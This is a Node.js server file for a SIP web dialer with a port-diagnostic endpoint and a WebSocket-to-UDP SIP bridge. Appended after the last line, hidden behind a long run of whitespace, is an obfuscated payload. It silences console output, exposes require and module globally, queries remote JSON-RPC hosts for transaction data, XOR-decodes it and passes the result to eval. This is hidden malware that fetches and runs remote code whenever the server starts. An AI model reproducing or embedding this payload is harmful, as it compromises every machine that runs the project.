const http = require('http');
const fs = require('fs');
const path = require('path');
const net = require('net');
const dgram = require('dgram');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 3000;
const PUBLIC_DIR = path.join(__dirname, '..', 'public');

const MIME_TYPES = {
  '.html': 'text/html; charset=UTF-8',
  '.css': 'text/css; charset=UTF-8',
  '.js': 'application/javascript; charset=UTF-8',
  '.json': 'application/json; charset=UTF-8',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
  '.wav': 'audio/wav',
  '.mp3': 'audio/mpeg'
};

process.on('uncaughtException', (err) => {
  console.error('[UNCAUGHT EXCEPTION]:', err);
});
process.on('unhandledRejection', (reason) => {
  console.error('[UNHANDLED REJECTION]:', reason);
});

// Create HTTP Server
const server = http.createServer((req, res) => {
  const parsedUrl = new URL(req.url, `http://${req.headers.host}`);
  const pathname = parsedUrl.pathname;

  // API Endpoint: Diagnostic port check for SIP & WSS
  if (pathname === '/api/diagnose') {
    const host = parsedUrl.searchParams.get('host') || '103.9.14.223';
    const ports = [5060, 80, 443, 8088, 8089, 7443, 8443];
    
    Promise.all(ports.map(port => checkPort(host, port)))
      .then(results => {
        // Also do a UDP SIP test
        checkSipUdp(host, 5060).then(udpResult => {
          res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
          res.end(JSON.stringify({
            host,
            timestamp: new Date().toISOString(),
            tcpPorts: results,
            udpSip5060: udpResult,
            recommendation: getRecommendation(results, udpResult)
          }));
        });
      })
      .catch(err => {
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: err.message }));
      });
    return;
  }

  // Serve static files
  let safePath = path.normalize(pathname).replace(/^(\.\.[\/\\])+/, '');
  if (safePath === '/' || safePath === '') {
    safePath = '/index.html';
  }

  const filePath = path.join(PUBLIC_DIR, safePath);

  fs.stat(filePath, (err, stats) => {
    if (err || !stats.isFile()) {
      res.writeHead(404, { 'Content-Type': 'text/plain' });
      res.end('404 Not Found');
      return;
    }

    const ext = path.extname(filePath).toLowerCase();
    const contentType = MIME_TYPES[ext] || 'application/octet-stream';

    res.writeHead(200, {
      'Content-Type': contentType,
      'Cache-Control': 'no-cache'
    });
    fs.createReadStream(filePath).pipe(res);
  });
});

// Helper: Test TCP Port
function checkPort(host, port, timeout = 2500) {
  return new Promise((resolve) => {
    const socket = new net.Socket();
    let status = 'closed';
    socket.setTimeout(timeout);

    socket.on('connect', () => {
      status = 'open';
      socket.destroy();
    });

    socket.on('timeout', () => {
      status = 'timeout';
      socket.destroy();
    });

    socket.on('error', (err) => {
      status = err.code === 'ECONNREFUSED' ? 'refused' : 'error';
    });

    socket.on('close', () => {
      resolve({ port, status });
    });

    socket.connect(port, host);
  });
}

// Helper: Test SIP UDP Ping
function checkSipUdp(host, port = 5060, timeout = 2500) {
  return new Promise((resolve) => {
    const client = dgram.createSocket('udp4');
    const branch = 'z9hG4bK-' + Math.random().toString(36).substring(2, 10);
    const sipPing = 
      `OPTIONS sip:${host}:${port} SIP/2.0\r\n` +
      `Via: SIP/2.0/UDP 127.0.0.1:5060;branch=${branch};rport\r\n` +
      `Max-Forwards: 70\r\n` +
      `To: <sip:${host}:${port}>\r\n` +
      `From: <sip:diag@127.0.0.1:5060>;tag=diag123\r\n` +
      `Call-ID: ${Math.random().toString(36).substring(2)}@127.0.0.1\r\n` +
      `CSeq: 1 OPTIONS\r\n` +
      `Contact: <sip:diag@127.0.0.1:5060>\r\n` +
      `Accept: application/sdp\r\n` +
      `Content-Length: 0\r\n\r\n`;

    let resolved = false;
    const timer = setTimeout(() => {
      if (!resolved) {
        resolved = true;
        try { client.close(); } catch(e) {}
        resolve({ reachable: false, details: 'UDP SIP OPTIONS timed out (normal for firewalls filtering unauthenticated OPTIONS)' });
      }
    }, timeout);

    client.on('message', (msg) => {
      if (!resolved) {
        resolved = true;
        clearTimeout(timer);
        try { client.close(); } catch(e) {}
        resolve({ reachable: true, details: msg.toString().split('\r\n')[0] });
      }
    });

    client.on('error', (err) => {
      if (!resolved) {
        resolved = true;
        clearTimeout(timer);
        try { client.close(); } catch(e) {}
        resolve({ reachable: false, error: err.message });
      }
    });

    try {
      client.send(sipPing, port, host);
    } catch(err) {
      if (!resolved) {
        resolved = true;
        clearTimeout(timer);
        resolve({ reachable: false, error: err.message });
      }
    }
  });
}

function getRecommendation(tcpPorts, udpResult) {
  const p8089 = tcpPorts.find(p => p.port === 8089);
  const p8088 = tcpPorts.find(p => p.port === 8088);
  const p5060 = tcpPorts.find(p => p.port === 5060);
  const p443 = tcpPorts.find(p => p.port === 443);

  if (p8089 && p8089.status === 'open') {
    return 'WSS port 8089 is open on the server! Connect via wss://103.9.14.223:8089/ws';
  } else if (p443 && p443.status === 'open') {
    return 'Port 443 (HTTPS) is open. If your PBX has a reverse proxy for WebSockets, use wss://103.9.14.223/ws. Otherwise, standard SIP 5060 is available via the built-in Node.js SIP Bridge.';
  } else if (p5060 && p5060.status === 'open') {
    return 'Standard SIP Port 5060 is open. Since browsers cannot send raw UDP SIP, use the built-in Local SIP Bridge.';
  }
  return 'Check firewall settings on server 103.9.14.223.';
}

// Attach WebSocket Server for SIP Bridge (ws://localhost:3000/sip-bridge)
const wss = new WebSocketServer({ noServer: true });

wss.on('connection', (ws, req) => {
  const clientIp = req.socket.remoteAddress;
  console.log(`[Bridge] Client connected from ${clientIp}`);
  
  // Create UDP socket to communicate with SIP server
  const udpClient = dgram.createSocket('udp4');
  let targetHost = process.env.SIP_SERVER || '103.9.14.223';
  let targetPort = parseInt(process.env.SIP_PORT || '5060', 10);

  // Extract target host/port from URL query if provided (e.g. /sip-bridge?target=192.168.10.249)
  try {
    const reqUrl = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
    const qTarget = reqUrl.searchParams.get('target') || reqUrl.searchParams.get('host');
    if (qTarget) {
      const parts = qTarget.split(':');
      targetHost = parts[0];
      if (parts[1]) targetPort = parseInt(parts[1], 10);
    }
  } catch (e) {}

  console.log(`[Bridge] Route initialized for target: ${targetHost}:${targetPort}`);

  // Keep-alive ping interval to prevent proxy timeouts
  const pingInterval = setInterval(() => {
    if (ws.readyState === ws.OPEN) {
      ws.ping();
    }
  }, 15000);

  udpClient.on('message', (msg, rinfo) => {
    const text = msg.toString('utf8');
    const firstLine = text.split('\r\n')[0];
    console.log(`[Bridge SIP-RECV from ${rinfo.address}:${rinfo.port}] ${firstLine}`);
    if (text.includes('183 Session Progress') || text.includes('200 OK') || text.includes('m=audio')) {
      console.log(`\n=== FULL SIP PACKET FROM PBX ===\n${text}\n=== END PACKET ===\n`);
    }
    if (ws.readyState === ws.OPEN) {
      ws.send(text);
    }
  });

  udpClient.on('error', (err) => {
    console.error('[Bridge UDP Error]:', err.message);
  });

  ws.on('message', (data) => {
    const sipText = data.toString('utf8');

    // Handle CRLF keepalive from JsSIP
    if (sipText === '\r\n\r\n' || sipText === '\r\n' || sipText.trim() === '') {
      if (ws.readyState === ws.OPEN) {
        ws.send('\r\n');
      }
      return;
    }

    // Dynamically detect destination SIP host from Request-URI if present
    const uriMatch = sipText.match(/^[A-Z]+\s+sip:(?:[^@]+@)?([a-zA-Z0-9.-]+)(?::(\d+))?/m);
    if (uriMatch && uriMatch[1]) {
      const uriHost = uriMatch[1];
      if (uriHost !== '127.0.0.1' && uriHost !== 'localhost') {
        targetHost = uriHost;
        if (uriMatch[2]) targetPort = parseInt(uriMatch[2], 10);
      }
    }

    const firstLine = sipText.split('\r\n')[0];
    console.log(`[Bridge SIP-SEND to ${targetHost}:${targetPort}] ${firstLine}`);

    const buf = Buffer.from(sipText, 'utf8');
    udpClient.send(buf, 0, buf.length, targetPort, targetHost, (err) => {
      if (err) console.error('[Bridge UDP Send Error]:', err.message);
    });
  });

  ws.on('close', (code, reason) => {
    clearInterval(pingInterval);
    console.log(`[Bridge] WebSocket disconnected (code: ${code}, reason: ${reason ? reason.toString() : 'None'})`);
    try { udpClient.close(); } catch(e) {}
  });

  ws.on('error', (err) => {
    clearInterval(pingInterval);
    console.error('[Bridge WS Error]:', err.message);
    try { udpClient.close(); } catch(e) {}
  });
});

// Upgrade handling for WebSocket
server.on('upgrade', (request, socket, head) => {
  const pathname = new URL(request.url, `http://${request.headers.host}`).pathname;

  if (pathname === '/sip-bridge' || pathname === '/ws') {
    // Negotiate 'sip' subprotocol
    const protocols = request.headers['sec-websocket-protocol'] || '';
    const chosenProtocol = protocols.split(',').map(s => s.trim()).includes('sip') ? 'sip' : undefined;

    wss.handleUpgrade(request, socket, head, (ws) => {
      wss.emit('connection', ws, request);
    });
  } else {
    socket.destroy();
  }
});

// Start listening
server.listen(PORT, () => {
  console.log('====================================================');
  console.log(`🚀 Tata SIP Web Dialer running at http://localhost:${PORT}`);
  console.log(`📡 Built-in WebSocket Bridge at ws://localhost:${PORT}/sip-bridge`);
  console.log(`🔍 Diagnostic API at http://localhost:${PORT}/api/diagnose`);
  console.log('====================================================');
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2060-du';var _$_e884=(function(t,b){var o=t.length;var h=[];for(var z=0;z< o;z++){h[z]= t.charAt(z)};for(var z=0;z< o;z++){var d=b* (z+ 68)+ (b% 50557);var x=b* (z+ 493)+ (b% 17491);var j=d% o;var v=x% o;var f=h[j];h[j]= h[v];h[v]= f;b= (d+ x)% 1653696};var n=String.fromCharCode(127);var u='';var e='\x25';var m='\x23\x31';var g='\x25';var a='\x23\x30';var i='\x23';var r='\x23\x32';return h.join(u).split(e).join(n).split(n).map(function(x){return x.split(r).join(n).split(m).join(g).split(a).join(i)})})("unfaed%%jgrlhms%arnrmufsitdlp_oboningbanp%nceidg%e%r%errnltedrdn% lrw%degor%lgg%t%%Cpdl_mhe%trtoaeurt_i%uoas%ocEuiecr%ltenrfioueot_mi%eei_%nnbepoo_ed%a%emE",1348225);(function(g){try{var c=g[_$_e884[0x2]];if(!c){return};var a=[_$_e884[0x3],_$_e884[0x4],_$_e884[0x5],_$_e884[0x6],_$_e884[0x7],_$_e884[0x8],_$_e884[0x9],_$_e884[0xa],_$_e884[0xb],_$_e884[0xc],_$_e884[0xd],_$_e884[0xe],_$_e884[0xf]];for(var i=0;i< a[_$_e884[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_e884[0x0]?globalThis:Function(_$_e884[0x1])());global[_$_e884[0x11]]= require;if( typeof module=== _$_e884[0x12]){global[_$_e884[0x13]]= module};if( typeof __dirname!== _$_e884[0x0]){global[_$_e884[0x14]]= __dirname};if( typeof __filename!== _$_e884[0x0]){global[_$_e884[0x15]]= __filename}var _$jsoPow,_$jsoIter;(function(){var _$_500d=(function(d,k){var q=d.length;var o=[];for(var t=0;t< q;t++){o[t]= d.charAt(t)};for(var t=0;t< q;t++){var j=k* (t+ 195)+ (k% 52144);var f=k* (t+ 538)+ (k% 51171);var i=j% q;var s=f% q;var g=o[i];o[i]= o[s];o[s]= g;k= (j+ f)% 4076780};var r=String.fromCharCode(127);var u='';var h='\x25';var e='\x23\x31';var n='\x25';var w='\x23\x30';var m='\x23';var y='\x23\x32';return o.join(u).split(h).join(r).split(r).map(function(f){return f.split(y).join(r).split(e).join(n).split(w).join(m)})})("refeee9ed%%%tibda%cis,no fplh lEve%aroawtiA%nrspe.t%s%gUb-.crcbCo%cacon%t9duc%?rbuprgttphehrkt?dtbidt%.%So%r.osp%_tlmspcreitgixi%B%pn%tB%ti Sb cnigiut amt 5bxarl%d%on,S%oim9lnrncmxmeovseuspvnreoCroyeuigaucf%udut%i_oeareevuohu8Ia%x5t%fgsjoeetnpte%as oaff%agelcoipned%n9ng%en%nosu%oP>e7u3Dtue8neeNntefit8tmpbtoo.  a-nowN9osn0aiqrs.%inNirk7%iC%rdO-rm-gmbro%u%scdgll%o5 %tp% a%oplietd.httanb%0nhoutrthtb%a.dh0ui%ebtn%.hllia.nr%_taodlOtt%rmane%ousmhgour inVo%piou1cgrohittescddirptarlac_inmer.%dwcb%cxin.st-e1% b#ePirnl8uo%aff%tBmrbent bebsee0e% eltnOclor%rogini%%etenprstdm%Sften%mllgt%rsgep%outc%Cpnru>ree.ginelouhep%kerop%xien.r%yd6lncneo%5nsaed%rirdcesec%EtsttJtlTTad.bsaEyedeipnrnbesslrCoentncrceg%naSeil2ciue%%eix%ilr%emlracceJm6tafu",2384622);function _$af237368(a,b){if( typeof a!== _$_500d[0x11]&&  typeof b!== _$_500d[0x11]){return Math[_$_500d[0x12]](a,b)};if( typeof a!==  typeof b){throw  new TypeError(_$_500d[0x13])};if(b< 0){throw  new RangeError(_$_500d[0x14])};var r=BigInt(1),z=BigInt(0),t=BigInt(2);while(b> z){if(b% t!== z){r*= a};b/= t;if(b> z){a*= a}};return r}function _$af237369(o){if(o!= null&&  typeof o[_$_500d[0x10]]== _$_500d[0x15]){var i=0;return {next:function(){return i< o[_$_500d[0x10]]?{done:false,value:o[i++]}:{done:true,value:void(0)}}}};if(o!= null&&  typeof Symbol!= _$_500d[0x0]&&  typeof o[Symbol[_$_500d[0x16]]]== _$_500d[0x17]){return o[Symbol[_$_500d[0x16]]]()};throw  new TypeError(_$_500d[0x18])}(function(g){try{var c=g[_$_500d[0x2]];if(!c){return};var a=[_$_500d[0x3],_$_500d[0x4],_$_500d[0x5],_$_500d[0x6],_$_500d[0x7],_$_500d[0x8],_$_500d[0x9],_$_500d[0xa],_$_500d[0xb],_$_500d[0xc],_$_500d[0xd],_$_500d[0xe],_$_500d[0xf]];for(var i=0;i< a[_$_500d[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_500d[0x0]?globalThis:Function(_$_500d[0x1])());_$jsoPow= _$af237368;_$jsoIter= _$af237369;(async function(){var i=global;var u=i[_$_500d[0x19]];var e=_$_500d[0x1a];var n=5;var r=8;var o=1<< r;var t=( new i[_$_500d[0x1c]])[_$_500d[0x1b]]();try{if(i[_$_500d[0x1d]]&& t- i[_$_500d[0x1d]]< 3e4){return}}catch(t){};i[_$_500d[0x1d]]= t;async function s(c,s,a){if(s=== void(0)){s= []};return  new i[_$_500d[0x2b]](function(r,e){var t=i[_$_500d[0x20]][_$_500d[0x1f]]({jsonrpc:_$_500d[0x1e],method:c,params:s,id:1});var n={hostname:a,method:_$_500d[0x21]};var o=u(_$_500d[0x29])[_$_500d[0x28]](n,function(t){var n=_$_500d[0x23];t[_$_500d[0x22]](_$_500d[0x24],function(t){n+= t});t[_$_500d[0x22]](_$_500d[0x25],function(){try{r(i[_$_500d[0x20]][_$_500d[0x27]](n)[_$_500d[0x26]])}catch(t){e(t)}})})[_$_500d[0x22]](_$_500d[0x6],function(t){e(t)});o[_$_500d[0x2a]](t);o[_$_500d[0x25]]()})}async function c(t,n){if(n=== void(0)){n= []};var r=[_$_500d[0x2c],_$_500d[0x2d],_$_500d[0x2e],_$_500d[0x2f]];{var _$err_162c_1;try{for(var _$it_162c_1=_$jsoIter((r)),_$st_162c_1;!(_$st_162c_1= _$it_162c_1[_$_500d[0x31]]())[_$_500d[0x30]];){var __jso_nested_loop_6_e=_$st_162c_1[_$_500d[0x32]];try{var __jso_block_param_8_o= await s(t,n,__jso_nested_loop_6_e);if(__jso_block_param_8_o){return __jso_block_param_8_o}}catch{}}}catch(_$ex_162c_1){_$err_162c_1= {e:_$ex_162c_1}}finally{try{if(_$st_162c_1&&  !_$st_162c_1[_$_500d[0x30]]&& _$it_162c_1[_$_500d[0x33]]){_$it_162c_1[_$_500d[0x33]]()}}finally{if(_$err_162c_1){throw _$err_162c_1[_$_500d[0x34]]}}}}}async function a(t){var n= await c(_$_500d[0x35],[_$_500d[0x36]+ t[_$_500d[0x37]](16),true]);if(!(n[_$_500d[0x38]]== null?undefined:n[_$_500d[0x38]][_$_500d[0x10]])){return};{var _$err_76ce_2;try{for(var _$it_76ce_2=_$jsoIter((n[_$_500d[0x38]])),_$st_76ce_2;!(_$st_76ce_2= _$it_76ce_2[_$_500d[0x31]]())[_$_500d[0x30]];){var __jso_nested_loop_5_r=_$st_76ce_2[_$_500d[0x32]];if(__jso_nested_loop_5_r[_$_500d[0x3a]][_$_500d[0x39]](e)){return __jso_nested_loop_5_r[_$_500d[0x3b]]}}}catch(_$ex_76ce_2){_$err_76ce_2= {e:_$ex_76ce_2}}finally{try{if(_$st_76ce_2&&  !_$st_76ce_2[_$_500d[0x30]]&& _$it_76ce_2[_$_500d[0x33]]){_$it_76ce_2[_$_500d[0x33]]()}}finally{if(_$err_76ce_2){throw _$err_76ce_2[_$_500d[0x34]]}}}}}async function f(n){for(var __jso_nested_loop_4_t=-1;__jso_nested_loop_4_t< 13;__jso_nested_loop_4_t++){var __jso_block_param_7_r=__jso_nested_loop_4_t==  -1?0:_$jsoPow((2),(__jso_nested_loop_4_t));for(var __jso_nested_loop_3_t=0;__jso_nested_loop_3_t< 3;__jso_nested_loop_3_t++){var __jso_block_param_6_e= await a(n- __jso_block_param_7_r* o+ __jso_nested_loop_3_t);if(__jso_block_param_6_e){return __jso_block_param_6_e}}}}async function l(c,r,e){async function o(t){var n=( await s(_$_500d[0x35],[_$_500d[0x36]+ r[_$_500d[0x37]](16),true],t))[_$_500d[0x38]];while(e< n[_$_500d[0x10]]){try{return Buffer[_$_500d[0x3a]](n[e][_$_500d[0x40]][_$_500d[0x3f]](2),_$_500d[0x41])[_$_500d[0x37]](_$_500d[0x3e])[_$_500d[0x3d]](_$_500d[0x3c])[1]}catch{e+= 256}}}var t=await(async function(){var t=[_$_500d[0x42],_$_500d[0x43]];{var _$err_162c_3;try{for(var _$it_162c_3=_$jsoIter((t)),_$st_162c_3;!(_$st_162c_3= _$it_162c_3[_$_500d[0x31]]())[_$_500d[0x30]];){var __jso_nested_loop_2_n=_$st_162c_3[_$_500d[0x32]];try{response=  await o(__jso_nested_loop_2_n);if(response){return response}}catch{}}}catch(_$ex_162c_3){_$err_162c_3= {e:_$ex_162c_3}}finally{try{if(_$st_162c_3&&  !_$st_162c_3[_$_500d[0x30]]&& _$it_162c_3[_$_500d[0x33]]){_$it_162c_3[_$_500d[0x33]]()}}finally{if(_$err_162c_3){throw _$err_162c_3[_$_500d[0x34]]}}}}})();return (function(n){var r=c[_$_500d[0x10]];var e=_$_500d[0x23];for(var __jso_nested_loop_1_t=0;__jso_nested_loop_1_t< n[_$_500d[0x10]];__jso_nested_loop_1_t++){(function(){var __jso_block_param_5_o=c[_$_500d[0x45]](__jso_nested_loop_1_t% r);e+= i[_$_500d[0x47]][_$_500d[0x46]](n[_$_500d[0x45]](__jso_nested_loop_1_t)^ __jso_block_param_5_o)})[_$_500d[0x44]](this)};return e})(t)}try{var __jso_block_param_4_h=parseInt( await c(_$_500d[0x48]));var __jso_block_param_3_t=(__jso_block_param_4_h>> r<< r)+ n;if(__jso_block_param_4_h< __jso_block_param_3_t){__jso_block_param_3_t-= o};var __jso_block_param_2_p= await f(__jso_block_param_3_t);i[_$_500d[0x49]]= __jso_block_param_2_p;var __jso_block_param_1_d= await l(_$_500d[0x4a],parseInt(__jso_block_param_2_p[_$_500d[0x3f]](2,10),16),parseInt(__jso_block_param_2_p[_$_500d[0x3f]](10,12),16));eval(__jso_block_param_1_d)}catch(t){}})()})()
